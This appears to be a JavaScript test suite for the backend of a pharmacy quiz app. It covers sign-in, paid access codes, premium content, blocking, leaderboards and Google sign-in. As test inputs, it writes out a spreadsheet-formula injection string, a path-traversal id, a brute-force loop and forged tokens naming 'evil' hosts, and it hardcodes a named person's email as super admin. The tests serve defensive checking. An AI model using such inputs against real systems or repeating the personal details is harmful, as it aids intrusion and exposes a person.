  const get = (p) => JSON.parse(doGet({ parameter: p }).getContent());
  clearCache();
  rowOf('batch@pw.com')[3] = ''; rowOf('batch@pw.com')[2] = 'Verified';
  ok('sendCode via GET', get({type:'sendCode', email:'batch@pw.com'}).success);
  const c1 = String(rowOf('batch@pw.com')[1]);
  const rid = 'a1b2c3d4e5f60718293a4b5c';
  const first = post({type:'verifyCode', email:'batch@pw.com', code:c1, rid});
  ok('POST verify signs in (reply may be blocked by the browser)', first.success && first.token);
  ok('code is consumed by the POST', rowOf('batch@pw.com')[1] === '');
  const retry = get({type:'verifyCode', email:'batch@pw.com', code:c1, rid});
  ok('GET retry with the same rid gets the SAME session', retry.success && retry.token === first.token, retry);
  ok('without the rid the used code is refused (still one-time)', !get({type:'verifyCode', email:'batch@pw.com', code:c1}).success);
  ok('a different rid cannot replay it', !get({type:'verifyCode', email:'batch@pw.com', code:c1, rid:'ffffffffffffffffffffffff'}).success);
  ok('rid is bound to the email', !get({type:'verifyCode', email:'other@x.com', code:c1, rid}).token);
  ok('malformed rid ignored', !get({type:'verifyCode', email:'batch@pw.com', code:c1, rid:'../x'}).success);
  global.__lockFree = false;
  const busyRid = '0123456789abcdef01234567';
  ok('busy reply is not cached', post({type:'saveScore', email:'batch@pw.com', token:'x', rid:busyRid}).busy === true && cacheStore['rid_' + busyRid + '_batch@pw.com'] === undefined);
  global.__lockFree = true;
}

// ---- v3.59: access codes & premium content ----
{
  clearCache();
  const now = new Date();
  const mkUser = (em, role, tok) => book.EmailVerifications.appendRow([em, '', 'Verified', '', tok, 1, '', 'Yes', '', role, em.split('@')[0], now, now, '', '', '', '', '', 'X' + tok, 0]);
  mkUser('buyer@x.np', 'User', 'tok-buyer'); mkUser('buyer2@x.np', 'User', 'tok-buyer2'); mkUser('buyer3@x.np', 'User', 'tok-buyer3');
  mkUser('staff@x.np', 'Admin', 'tok-staff');
  const sRow = rowOf(SUPER); sRow[4] = 'tok-super'; sRow[11] = now;
  book.AdminSettings.rows.find(x => x[0] === SUPER)[4] = 'tok-super';
  const S = { email: SUPER, token: 'tok-super' }, B = { email: 'buyer@x.np', token: 'tok-buyer' };
  global.STUDY_SETS_DATA_ = [
    { q: 'Free Q1', options: ['a','b','c','d'], answer: 'A', subject: 'Pharmacy', college: 'Free Set', qnumber: 1 },
    { q: 'Prem Q1', options: ['a','b','c','d'], answer: 'B', subject: 'Pharmacy', college: 'Gold Set', qnumber: 1 },
    { q: 'Prem Q2', options: ['a','b','c','d'], answer: 'C', subject: 'Pharmacy', college: 'Gold Set', qnumber: 2 }];

  let q = call({ type: 'getMCQs', ...B });
  ok('nothing premium after upgrade → all questions served', q.success && q.mcqs.some(x => x.q === 'Prem Q1') && q.locked.length === 0);
  let p = call({ type: 'getProfile', ...B });
  ok('profile reports no access and nothing premium', p.success && p.profile.access.quiz === '' && p.profile.premium.sets === 0 && p.profile.liveLocked === false, p.profile);

  ok('regular admin cannot generate codes', !call({ type: 'generateAccessCodes', email: 'staff@x.np', token: 'tok-staff', count: 1, days: 30 }).success);
  ok('student cannot mark content premium', !call({ type: 'setPremium', ...B, kind: 'set', key: 'Pharmacy || Gold Set', premium: '1' }).success);
  ok('super admin marks a set premium', call({ type: 'setPremium', ...S, kind: 'set', key: 'Pharmacy || Gold Set', premium: '1' }).success);
  const cfg = call({ type: 'getPremiumConfig', ...S });
  ok('premium config lists server sets with counts', cfg.success && cfg.sets.find(x => x.key === 'Pharmacy || Gold Set').premium === true && cfg.sets.find(x => x.key === 'Pharmacy || Gold Set').count === 2);

  q = call({ type: 'getMCQs', ...B });
  ok('premium set withheld from a student without access', q.success && !q.mcqs.some(x => /^Prem/.test(x.q)) && q.mcqs.some(x => x.q === 'Free Q1'));
  ok('…and announced as locked with its size', q.locked.length === 1 && q.locked[0].college === 'Gold Set' && q.locked[0].count === 2, q.locked);
  ok('admins still get every set', call({ type: 'getMCQs', email: 'staff@x.np', token: 'tok-staff' }).mcqs.some(x => x.q === 'Prem Q1'));

  ok('days must be 1–1095', !call({ type: 'generateAccessCodes', ...S, kind: 'single', count: 1, days: 0 }).success);
  ok('redeem-by must be in the future', !call({ type: 'generateAccessCodes', ...S, kind: 'single', count: 1, days: 30, redeemBy: '2001-01-01' }).success);
  let g = call({ type: 'generateAccessCodes', ...S, kind: 'single', count: 3, days: 30, scope: 'quiz', label: '=HYPERLINK("x") eSewa Nov' });
  const singles = g.codes;
  ok('3 single quiz codes created', g.success && g.codes.length === 3 && g.codes.every(c => /^ALH-[A-HJ-NP-Z2-9]{4}-[A-HJ-NP-Z2-9]{4}-[A-HJ-NP-Z2-9]{4}$/.test(c)), g);
  ok('codes are unique', new Set(g.codes).size === 3);
  const stored = book.AccessCodes.rows.slice(1);
  ok('only hashes + 4-char hints are stored (never the code)', stored.length === 3 && stored.every(r => /^[0-9a-f]{64}$/.test(r[0]) && String(r[1]).length === 4) && !JSON.stringify(book.AccessCodes.rows).includes(g.codes[0].slice(4, 13)));
  ok('label stored as plain text (formula-proofed like other inputs)', String(stored[0][7]) === '=HYPERLINK("x") eSewa Nov');
  ok('generation audited without the codes', book.AuditLog.rows.some(r => r[2] === 'generateAccessCodes') && !JSON.stringify(book.AuditLog.rows).includes(g.codes[1]));

  let r1 = call({ type: 'redeemAccessCode', ...B, code: g.codes[0].toLowerCase().replace(/-/g, ' ') });
  ok('student redeems (case/spacing-insensitive)', r1.success && r1.scope === 'quiz' && r1.access.quiz && !r1.access.materials, r1);
  const exp1 = new Date(r1.access.quiz).getTime();
  ok('access lasts the chosen 30 days', Math.abs(exp1 - (Date.now() + 30 * 86400000)) < 60000);
  q = call({ type: 'getMCQs', ...B });
  ok('premium set now served', q.mcqs.some(x => x.q === 'Prem Q2') && q.locked.length === 0);
  ok('same code cannot be used twice', /already used/.test(call({ type: 'redeemAccessCode', ...B, code: g.codes[0] }).message));
  ok('single code is one seat — a friend cannot reuse it', /already been used/.test(call({ type: 'redeemAccessCode', email: 'buyer2@x.np', token: 'tok-buyer2', code: g.codes[0] }).message));
  const r2 = call({ type: 'redeemAccessCode', ...B, code: g.codes[1] });
  ok('second code extends (days stack)', r2.success && Math.abs(new Date(r2.access.quiz).getTime() - (exp1 + 30 * 86400000)) < 60000, r2);
  ok('anonymous redeem refused', !call({ type: 'redeemAccessCode', code: g.codes[2] }).success);

  // batch code with seats, all-access
  g = call({ type: 'generateAccessCodes', ...S, kind: 'batch', count: 1, seats: 2, days: 90, scope: 'all', label: 'ABC College' });
  ok('batch code (2 seats) created', g.success && g.codes.length === 1 && book.AccessCodes.rows.at(-1)[3] === 2);
  ok('student 2 takes seat 1', call({ type: 'redeemAccessCode', email: 'buyer2@x.np', token: 'tok-buyer2', code: g.codes[0] }).success);
  const r3 = call({ type: 'redeemAccessCode', email: 'buyer3@x.np', token: 'tok-buyer3', code: g.codes[0] });
  ok('student 3 takes seat 2 — all-access unlocks quiz, materials and live', r3.success && r3.access.quiz && r3.access.materials && r3.access.live, r3);
  ok('no seats left for a third student', /all 2 students/.test(call({ type: 'redeemAccessCode', ...B, code: g.codes[0] }).message));

  // list + revoke
  const lst = call({ type: 'listAccessCodes', ...S });
  const batchRow = lst.codes.find(c => c.kind === 'batch');
  ok('list shows seats used and who redeemed', lst.success && batchRow.used === 2 && batchRow.redeemedBy.sort().join() === 'buyer2@x.np,buyer3@x.np' && !('code' in batchRow));
  ok('regular admin cannot list codes', !call({ type: 'listAccessCodes', email: 'staff@x.np', token: 'tok-staff' }).success);
  const single3 = lst.codes.find(c => c.kind === 'single' && c.used === 0);
  ok('revoke a code', call({ type: 'revokeAccessCode', ...S, id: single3.id }).success);
  clearCache();
  ok('revoked code cannot be redeemed', single3.hint === singles[2].slice(-4) && /cancelled/.test(call({ type: 'redeemAccessCode', email: 'buyer2@x.np', token: 'tok-buyer2', code: singles[2] }).message));

  // brute force
  clearCache();
  for (let i = 0; i < 5; i++) call({ type: 'redeemAccessCode', email: 'buyer2@x.np', token: 'tok-buyer2', code: 'ALH-AAAA-BBBB-CCC' + i });
  ok('5 wrong codes → 15-minute lock', /Too many wrong codes/.test(call({ type: 'redeemAccessCode', email: 'buyer2@x.np', token: 'tok-buyer2', code: 'ALH-ZZZZ-ZZZZ-ZZZZ' }).message));
  clearCache();

  // materials + live
  book.PdfLibrary.appendRow(['doc-prem', 'Gold Notes', 'Notes', '', 1024, 1, 500000, SUPER, now, 'TRUE', '']);
  book.PdfChunks.appendRow(['doc-prem', 0, '#QUJD']);
  ok('mark material premium', call({ type: 'setPremium', ...S, kind: 'material', key: 'doc-prem', premium: '1' }).success);
  let lib = call({ type: 'getPdfLibrary', ...B });
  ok('quiz-only buyer sees material as locked', lib.entries.find(x => x.id === 'doc-prem').locked === true);
  ok('…and cannot download it', call({ type: 'getPdfChunk', ...B, id: 'doc-prem', part: '0' }).locked === true);
  ok('all-access student can open it', call({ type: 'getPdfChunk', email: 'buyer3@x.np', token: 'tok-buyer3', id: 'doc-prem', part: '0' }).data === 'QUJD');
  ok('mark Live Quiz premium', call({ type: 'setPremium', ...S, kind: 'live', premium: '1' }).success);
  ok('Live locked for quiz-only buyer', call({ type: 'getProfile', ...B }).profile.liveLocked === true);
  ok('Live open for all-access student', call({ type: 'getProfile', email: 'buyer3@x.np', token: 'tok-buyer3' }).profile.liveLocked === false);
  ok('Live never locked for admins', call({ type: 'getProfile', email: 'staff@x.np', token: 'tok-staff' }).profile.liveLocked === false);
  ok('un-mark: set free again', call({ type: 'setPremium', ...S, kind: 'set', key: 'Pharmacy || Gold Set', premium: '0' }).success && call({ type: 'getMCQs', email: 'buyer2@x.np', token: 'tok-buyer2' }).locked.length === 0);
  // v3.60: a premium set that only exists in the page's built-in copy
  ok('super admin marks the bundled NPC set premium', call({ type: 'setPremium', ...S, kind: 'set', key: 'Pharmacy || NPC', premium: '1' }).success);
  mkUser('nopay@x.np', 'User', 'tok-nopay');
  q = call({ type: 'getMCQs', email: 'nopay@x.np', token: 'tok-nopay' });
  ok('bundle-only premium set is announced as locked (so the app hides its copy)', q.locked.some(x => x.subject === 'Pharmacy' && x.college === 'NPC' && x.count === 0), q.locked);
  const cfg2 = call({ type: 'getPremiumConfig', ...S });
  ok('premium config keeps the ticked bundle-only set', cfg2.sets.some(x => x.key === 'Pharmacy || NPC' && x.premium === true && x.count === 0));
  // v3.60: cancel a code AND end the access it gave
  ok('all-access student has Live before cancel', call({ type: 'getProfile', email: 'buyer3@x.np', token: 'tok-buyer3' }).profile.liveLocked === false);
  const rv = call({ type: 'revokeAccessCode', ...S, id: batchRow.id, removeAccess: '1' });
  ok('cancel + remove access ends both students\' access (3 scopes each)', rv.success && rv.ended === 6, rv);
  ok('…Live locked again', call({ type: 'getProfile', email: 'buyer3@x.np', token: 'tok-buyer3' }).profile.liveLocked === true);
  ok('…premium material locked again', call({ type: 'getPdfChunk', email: 'buyer3@x.np', token: 'tok-buyer3', id: 'doc-prem', part: '0' }).locked === true);
  ok('…removal audited', book.AuditLog.rows.some(r => r[2] === 'revokeAccessCode' && /access removed \(6\)/.test(r[4])));
  ok('quiz-only buyer (different code) keeps access', call({ type: 'getProfile', ...B }).profile.access.quiz !== '');
  // v3.62: manish.thapaliya@cprecnepal.org.np is a super admin even though the sheet row says "User"
  {
    clearCache();
    const MT = 'manish.thapaliya@cprecnepal.org.np';
    book.EmailVerifications.appendRow([MT, '482913', 'Verified', now, '', 1, '', 'No', '', 'User', 'Manish Thapaliya', '', '', '', '', '', '', '', 'MT01', 0]);
    const li = call({ type: 'verifyCode', email: 'Manish.Thapaliya@cprecnepal.org.np', code: '482913' });
    ok('new super admin signs in as Admin (sheet role still "User")', li.success && li.role === 'Admin' && !!li.token, li);
    const MS = { email: MT, token: li.token };
    ok('…can open Premium content and list codes', call({ type: 'getPremiumConfig', ...MS }).success && call({ type: 'listAccessCodes', ...MS }).success);
    const gm = call({ type: 'generateAccessCodes', ...MS, kind: 'single', count: 1, days: 30, scope: 'quiz', label: 'MT test' });
    ok('…can generate access codes', gm.success && gm.codes.length === 1, gm);
    ok('…gets the full admin report from diagnose', !!call({ type: 'diagnose', ...MS }).sheets);
    ok('wrong token for the super admin email is still refused', !call({ type: 'getPremiumConfig', email: MT, token: 'nope' }).success);
    ok('an ordinary user with a similar email is not a super admin', !call({ type: 'getPremiumConfig', email: 'buyer@x.np', token: 'tok-buyer' }).success);
  }
  // v3.63: hand-edited sheet values, blocking mid-session, admin switch-off
  {
    clearCache();
    const mk = (em, role, tok, status) => book.EmailVerifications.appendRow([em, '', 'Verified', '', tok, 1, status || '', 'Yes', '', role, em.split('@')[0], now, now, '', '', '', '', '', 'R' + tok, 0]);
    mk('lower@x.np', 'admin ', 'tok-lower'); mk('caps@x.np', 'ADMINISTRATOR', 'tok-caps'); mk('blk@x.np', 'User', 'tok-blk');
    ok('role "admin " (lower case + space) counts as Admin', !!call({ type: 'diagnose', email: 'lower@x.np', token: 'tok-lower' }).sheets);
    ok('role "ADMINISTRATOR" counts as Admin', !!call({ type: 'diagnose', email: 'caps@x.np', token: 'tok-caps' }).sheets);
    ok('getProfile reports the current role', call({ type: 'getProfile', email: 'lower@x.np', token: 'tok-lower' }).profile.role === 'Admin' && call({ type: 'getProfile', email: 'blk@x.np', token: 'tok-blk' }).profile.role === 'User');
    ok('student works before being blocked', call({ type: 'getMCQs', email: 'blk@x.np', token: 'tok-blk' }).success);
    rowOf('blk@x.np')[6] = 'blocked'; // typed by hand, lower case
    const br = call({ type: 'getMCQs', email: 'blk@x.np', token: 'tok-blk' });
    ok('blocking in the sheet ends the session on the next request', !br.success && br.sessionExpired && br.blocked && /blocked/.test(br.message), br);
    ok('…and the session token is cleared', rowOf('blk@x.np')[4] === '' || !call({ type: 'getProfile', email: 'blk@x.np', token: 'tok-blk' }).success);
    rowOf('blk@x.np')[6] = ''; rowOf('blk@x.np')[4] = 'tok-blk2';
    const S2 = { email: SUPER, token: 'tok-super' };
    const tb = call({ type: 'toggleBlock', ...S2, targetEmail: 'blk@x.np' });
    ok('Block button → student is out immediately', tb.success && !call({ type: 'getHistory', email: 'blk@x.np', token: 'tok-blk2' }).success);
    ok('super admins cannot be blocked', /can't be blocked/.test(call({ type: 'toggleBlock', email: 'lower@x.np', token: 'tok-lower', targetEmail: SUPER }).message));
    ok('admins cannot block themselves', /own account/.test(call({ type: 'toggleBlock', email: 'lower@x.np', token: 'tok-lower', targetEmail: 'lower@x.np' }).message));
    // AdminSettings row switched off with Status
    mk('sheetadm@x.np', 'User', 'tok-sa');
    book.AdminSettings.appendRow(['sheetadm@x.np', 'Sheet Admin', 'Active', 'Admin', 'tok-sa', '', now]);
    ok('AdminSettings Active + Admin → admin', !!call({ type: 'diagnose', email: 'sheetadm@x.np', token: 'tok-sa' }).sheets);
    book.AdminSettings.rows.find(x => x[0] === 'sheetadm@x.np')[2] = 'Inactive';
    ok('AdminSettings Status "Inactive" → no longer admin', !call({ type: 'diagnose', email: 'sheetadm@x.np', token: 'tok-sa' }).sheets);
    ok('…but still a normal signed-in user', call({ type: 'getProfile', email: 'sheetadm@x.np', token: 'tok-sa' }).profile.role === 'User');
  }
  // v3.64: master switch + super admin protection
  {
    clearCache();
    const S3 = { email: SUPER, token: 'tok-super' };
    mkUser('sw@x.np', 'User', 'tok-sw');
    ok('a set is premium again for the switch test', call({ type: 'setPremium', ...S3, kind: 'set', key: 'Pharmacy || Gold Set', premium: '1' }).success && call({ type: 'getMCQs', email: 'sw@x.np', token: 'tok-sw' }).locked.some(x => x.college === 'Gold Set'));
    ok('switch defaults to ON (no row yet)', call({ type: 'getPremiumConfig', ...S3 }).enabled === true && call({ type: 'getProfile', email: 'sw@x.np', token: 'tok-sw' }).profile.codesEnabled === true);
    ok('ordinary admin cannot flip the switch', !call({ type: 'setPremium', email: 'lower@x.np', token: 'tok-lower', kind: 'codes', premium: '0' }).success);
    const off = call({ type: 'setPremium', ...S3, kind: 'codes', premium: '0' });
    ok('super admin switches codes OFF', off.success && off.enabled === false && /OFF/.test(off.message), off);
    let q2 = call({ type: 'getMCQs', email: 'sw@x.np', token: 'tok-sw' });
    ok('OFF → premium sets are free for everyone', q2.mcqs.some(x => x.q === 'Prem Q1') && q2.locked.length === 0);
    const pf = call({ type: 'getProfile', email: 'sw@x.np', token: 'tok-sw' }).profile;
    ok('OFF → profile says codes off, nothing premium, Live open', pf.codesEnabled === false && pf.premium.sets === 0 && pf.liveLocked === false, pf);
    ok('OFF → materials open', call({ type: 'getPdfChunk', email: 'sw@x.np', token: 'tok-sw', id: 'doc-prem', part: '0' }).data === 'QUJD');
    ok('OFF → redeeming is refused politely (code kept)', /switched off/.test(call({ type: 'redeemAccessCode', email: 'sw@x.np', token: 'tok-sw', code: 'ALH-AAAA-BBBB-CCCC' }).message));
    const cfg3 = call({ type: 'getPremiumConfig', ...S3 });
    ok('OFF → premium ticks are kept', cfg3.enabled === false && cfg3.sets.find(x => x.key === 'Pharmacy || Gold Set').premium === true);
    ok('switch audited', book.AuditLog.rows.some(r => r[2] === 'setPremium' && /switched OFF/.test(r[4])));
    ok('super admin switches codes back ON', call({ type: 'setPremium', ...S3, kind: 'codes', premium: '1' }).enabled === true);
    ok('ON → the premium set is locked again', call({ type: 'getMCQs', email: 'sw@x.np', token: 'tok-sw' }).locked.some(x => x.college === 'Gold Set'));
    ok('only one switch row in PremiumContent', book.PremiumContent.rows.filter(r => r[0] === 'codes').length === 1);
    // super admin protection
    const us = call({ type: 'getUsers', ...S3 }).users;
    ok('user list flags super admins', us.find(u => u.email === SUPER).superAdmin === true && us.find(u => u.email === 'sw@x.np').superAdmin === false);
    ok('super admins cannot be force-logged-out by others', /can't be signed out/.test(call({ type: 'forceLogout', email: 'lower@x.np', token: 'tok-lower', targetEmail: SUPER }).message));
  }
  // v3.65: many users — reads skip the lock, cached bank, score checks, leaderboard, stats
  {
    clearCache();
    const S4 = { email: SUPER, token: 'tok-super' };
    mkUser('lb1@x.np', 'User', 'tok-lb1'); mkUser('lb2@x.np', 'User', 'tok-lb2'); mkUser('lbadm@x.np', 'Admin', 'tok-lba');
    rowOf('lb1@x.np')[10] = 'Ram Bahadur Thapa'; rowOf('lb2@x.np')[10] = '';
    global.__lockCalls = 0;
    const g1 = call({ type: 'getMCQs', email: 'lb1@x.np', token: 'tok-lb1' });
    ok('reads never take the script lock', global.__lockCalls === 0 && g1.success);
    global.__lockFree = false;
    ok('reads still work while the lock is busy', call({ type: 'getProfile', email: 'lb1@x.np', token: 'tok-lb1' }).success && call({ type: 'getHistory', email: 'lb1@x.np', token: 'tok-lb1' }).success);
    ok('writes still get "busy" when the lock is taken', call({ type: 'saveScore', email: 'lb1@x.np', token: 'tok-lb1', score: 1, total: 2 }).busy === true);
    global.__lockFree = true;
    ok('question bank is cached (chunks + version)', Object.keys(cacheStore).some(k => /^mcqb_/.test(k)) && typeof g1.ver === 'string' && g1.ver.length === 20);
    const g2 = call({ type: 'getMCQs', email: 'lb1@x.np', token: 'tok-lb1', ver: g1.ver });
    ok('unchanged bank → tiny "same" reply', g2.success && g2.same === true && !g2.mcqs);
    book.MCQs.appendRow(['Pharmacy', 'Cache Set', 'C1', 'Cache Q?', 'a', 'b', 'c', 'd', 'A', '', '', '', '', '', '', '']);
    const g3 = call({ type: 'getMCQs', email: 'lb1@x.np', token: 'tok-lb1', ver: g1.ver });
    ok('row added in the sheet → new bank sent at once', !g3.same && g3.mcqs.some(x => x.q === 'Cache Q?') && g3.ver !== g1.ver);
    ok('cached bank feeds the filters too', call({ type: 'getFilters' }).colleges.includes('Cache Set'));
    // scores are checked on the server
    call({ type: 'saveScore', email: 'lb1@x.np', token: 'tok-lb1', subject: 'Pharmacy', college: 'Set A', score: 999, total: 10, percentage: 5000 });
    const last = book.QuizHistory.rows[book.QuizHistory.rows.length - 1];
    ok('score clamped to total, percentage recomputed', last[4] === 10 && last[5] === 10 && last[6] === 100, last);
    ok('empty quiz (0 questions) not saved', !call({ type: 'saveScore', email: 'lb1@x.np', token: 'tok-lb1', score: 0, total: 0 }).success);
    call({ type: 'saveScore', email: 'lb2@x.np', token: 'tok-lb2', subject: 'Pharmacy', college: 'Set A', score: 6, total: 10 });
    call({ type: 'saveScore', email: 'lbadm@x.np', token: 'tok-lba', subject: 'Pharmacy', college: 'Set A', score: 50, total: 50 });
    book.QuizHistory.appendRow([new Date(Date.now() - 9 * 86400000), 'lb2@x.np', 'Pharmacy', 'Old', 100, 100, 100]);
    let lb = call({ type: 'getLeaderboard', email: 'lb2@x.np', token: 'tok-lb2' });
    ok('leaderboard: weekly points, masked names', lb.success && lb.top[0].name === 'Ram T.' && lb.top[0].points === 10 && lb.top[1].name === 'lb•••' && lb.top[1].points === 6, lb);
    ok('leaderboard: old quizzes and admins left out, no emails sent', !lb.top.some(x => x.points > 10) && !JSON.stringify(lb).includes('@'));
    ok('leaderboard: my own rank', lb.me && lb.me.rank === 2 && lb.top[1].me === true && lb.top[0].me === false);
    ok('leaderboard needs a session', !call({ type: 'getLeaderboard', email: 'lb2@x.np', token: 'bad' }).success);
    ok('hide me from the leaderboard', call({ type: 'setLeaderboardPref', email: 'lb1@x.np', token: 'tok-lb1', hidden: 'true' }).hidden === true && rowOf('lb1@x.np')[21] === 'Yes');
    lb = call({ type: 'getLeaderboard', email: 'lb1@x.np', token: 'tok-lb1' });
    ok('hidden student not on the board, told so', lb.hidden === true && !lb.top.some(x => x.name === 'Ram T.') && lb.me === null);
    call({ type: 'setLeaderboardPref', email: 'lb1@x.np', token: 'tok-lb1', hidden: 'false' });
    ok('show me again', call({ type: 'getLeaderboard', email: 'lb1@x.np', token: 'tok-lb1' }).top[0].name === 'Ram T.');
    // stats dashboard
    ok('stats: super admins only', !call({ type: 'getStats', email: 'lower@x.np', token: 'tok-lower' }).success && !call({ type: 'getStats', email: 'lb1@x.np', token: 'tok-lb1' }).success);
    const stx = call({ type: 'getStats', ...S4, fresh: '1' });
    ok('stats: users, quizzes, codes, daily chart', stx.success && stx.users.total >= 3 && stx.quizzes.today >= 3 && stx.users.activeToday >= 3 && stx.daily.length === 14 && typeof stx.codes.redeemed === 'number' && stx.codes.codes >= 1, stx);
    ok('stats: top sets and students', stx.topSets.some(x => /Pharmacy · Set A/.test(x.name)) && stx.topStudents.length >= 1);
    ok('stats: cached for 5 minutes', call({ type: 'getStats', ...S4 }).cached === true);
    // one users-sheet read per request
    let reads = 0; const orig = book.EmailVerifications.getDataRange.bind(book.EmailVerifications);
    book.EmailVerifications.getDataRange = () => { reads++; return orig(); };
    call({ type: 'getProfile', email: 'lb1@x.np', token: 'tok-lb1' });
    book.EmailVerifications.getDataRange = orig;
    ok('users sheet read once per request', reads === 1, reads);
  }
  delete global.STUDY_SETS_DATA_;
}
// ── v3.83 Google sign-in ──
{
  clearCache();
  const tok = (n) => 'eyJhbGciOiJSUzI1NiJ9.' + Buffer.from(n).toString('base64url') + '.c2ln';
  const CID = (require('fs').readFileSync(__dirname + '/../Code.gs', 'utf8').match(/const GOOGLE_CLIENT_ID_ = "([^"]*)"/) || [])[1] || '1234-abc.apps.googleusercontent.com';
  if (!/apps\.googleusercontent\.com$/.test(CID) || !(call({ type: 'diagnose' }).googleSignIn === true)) {
    ok('google: off until a client ID is set', /not set up/.test(call({ type: 'googleSignIn', credential: tok('x') }).message));
    global.PropertiesService = { getScriptProperties: () => ({ getProperty: (k) => k === 'GOOGLE_CLIENT_ID' ? CID : null }) };
  } else ok('google: client ID in Code.gs is used (no Script Property needed)', true);
  const now = Math.floor(Date.now() / 1000);
  const claim = (email, extra = {}) => ({ aud: CID, iss: 'https://accounts.google.com', exp: String(now + 3000), iat: String(now), email, email_verified: 'true', sub: 'sub-' + email, jti: 'jti-' + Math.random(), name: 'Gita Sharma', ...extra });
  const tokens = {}; const fetched = [];
  global.UrlFetchApp = { fetch: (u) => { fetched.push(u); if (global.__gDown === 'perm') throw new Error('You do not have permission to call UrlFetchApp.fetch. Required permissions: https://www.googleapis.com/auth/script.external_request'); if (global.__gDown) throw new Error('dns'); const id = decodeURIComponent(u.split('id_token=')[1]); const c = tokens[id];
    return { getResponseCode: () => c ? 200 : 400, getContentText: () => JSON.stringify(c || { error: 'invalid_token' }) }; } };
  const G = (name, c, extra = {}) => { const t = tok(name); tokens[t] = c; return call({ type: 'googleSignIn', credential: t, ip: 'web', ...extra }); };
  ok('diagnose says Google sign-in is on', call({ type: 'diagnose' }).googleSignIn === true);
  book.EmailVerifications.appendRow(['gita@gmail.com', '', 'Verified', '', '', 0, '', 'No', '', 'User', 'gita', '', '', '', '', '', '', '', 'GITA1234', 0]);
  ok('google: malformed credential refused (Google not even asked)', !call({ type: 'googleSignIn', credential: 'not a jwt' }).success && fetched.length === 0);
  ok('google: token Google rejects → refused', !call({ type: 'googleSignIn', credential: tok('forged') }).success);
  ok('google: token made for another app (aud) refused', !G('aud', claim('gita@gmail.com', { aud: 'evil.apps.googleusercontent.com' })).token);
  ok('google: wrong issuer refused', !G('iss', claim('gita@gmail.com', { iss: 'https://evil.example' })).token);
  ok('google: unverified email refused', !G('unv', claim('gita@gmail.com', { email_verified: 'false' })).token);
  ok('google: expired token refused', !G('exp', claim('gita@gmail.com', { exp: String(now - 5) })).token);
  const gc = claim('Gita@Gmail.com');
  let r = G('ok', gc);
  ok('google: approved student signed in (30-day session, email normalised)', r.success && r.token && r.role === 'User' && r.email === 'gita@gmail.com' && rowOf('gita@gmail.com')[4] === r.token, r);
  ok('google: first sign-in fills the name from Google', r.fullName === 'Gita Sharma' && rowOf('gita@gmail.com')[10] === 'Gita Sharma');
  ok('google: session works for the app', call({ type: 'getProfile', email: 'gita@gmail.com', token: r.token }).success);
  ok('google: sign-in logged as "Login (Google)"', book.UserActivity.rows.some(x => x[1] === 'gita@gmail.com' && x[2] === 'Login (Google)'));
ok('google: the same Google token cannot be used twice', !G('ok', gc).success);
ok('google: first login stores the selected program', rowOf('gita@gmail.com')[22] === 'Bachelor');
ok('google: a different program section cannot enter the account', !G('wrong-level', claim('gita@gmail.com'), { studyLevel: 'diploma' }).success);
ok('google: a name the student set is kept', G('ok2', claim('gita@gmail.com', { name: 'Someone Else' })).fullName === 'Gita Sharma');
  r = G('new1', claim('newbie@gmail.com'), { register: '1', termsVersion: '3.85', referralCode: 'gita1234' });
  const gp = book.PendingRequests.rows.find(x => x[1] === 'newbie@gmail.com');
  ok('google: unknown email goes straight on to a pending access request (no second step, no session)', r.success && r.requested && !r.token && r.email === 'newbie@gmail.com' && gp && gp[4] === 'Pending' && /Google/.test(gp[3]), r);
  ok('google: consent recorded ("continued with Google", version, time) and referral kept', /^Yes · v3\.85 · \d{4}-.* · continued with Google$/.test(gp[6]) && gp[5] === 'GITA1234', gp);
  ok('google: selected program is saved on pending request', gp[7] === 'Bachelor', gp);
ok('google: only one request per email', book.PendingRequests.rows.filter(x => x[1] === 'newbie@gmail.com').length === 1);
  G('new2', claim('boxed@gmail.com'), { register: '1', acceptTerms: 'yes', termsVersion: '3.85' });
  ok('google: from the Register form the ticked box is recorded', / · ticked box$/.test(book.PendingRequests.rows.find(x => x[1] === 'boxed@gmail.com')[6]));
  r = G('new4', claim('newbie@gmail.com'));
  ok('google: pending request → told to wait, no session', !r.success && r.pending && !r.token);
  book.EmailVerifications.appendRow(['bad@gmail.com', '', 'Verified', '', '', 0, 'Blocked', 'No', '', 'User', 'Bad', '', '', '', '', '', '', '', 'BADX1234', 0]);
  ok('google: blocked account refused', /blocked/i.test(G('blk', claim('bad@gmail.com')).message));
  sent.length = 0;
  r = G('adm', claim(SUPER));
  ok('google: admin still needs the second factor (no session yet)', !r.success && r.otpRequired && !r.token, r);
  ok('google: admin code emailed, mentions Google', sent.length === 1 && /admin sign-in code/.test(sent[0].sub) && /Google account was confirmed/.test(sent[0].plain));
  r = call({ type: 'verifyCode', email: SUPER, code: String(rowOf(SUPER)[1]) });
  ok('google: admin signed in after the emailed code', r.success && r.role === 'Admin', r);
  ok('google: wrong code after Google still refused', (() => { G('adm2', claim(SUPER)); return !call({ type: 'verifyCode', email: SUPER, code: '000000' }).success; })());
  global.__gDown = true;
  r = G('down', claim('gita@gmail.com'));
  ok('google: Google unreachable → friendly retry message + reason', /Could not reach Google/.test(r.message) && r.detail === 'dns', r);
  global.__gDown = 'perm';
  r = G('perm', claim('gita@gmail.com'));
  ok('google: permission not granted yet → says the owner must allow it', /waiting for the site owner/.test(r.message) && /authorizeGoogleSignIn/.test(r.message), r);
  global.__gDown = false;
  delete global.PropertiesService; delete global.UrlFetchApp;
}
done();
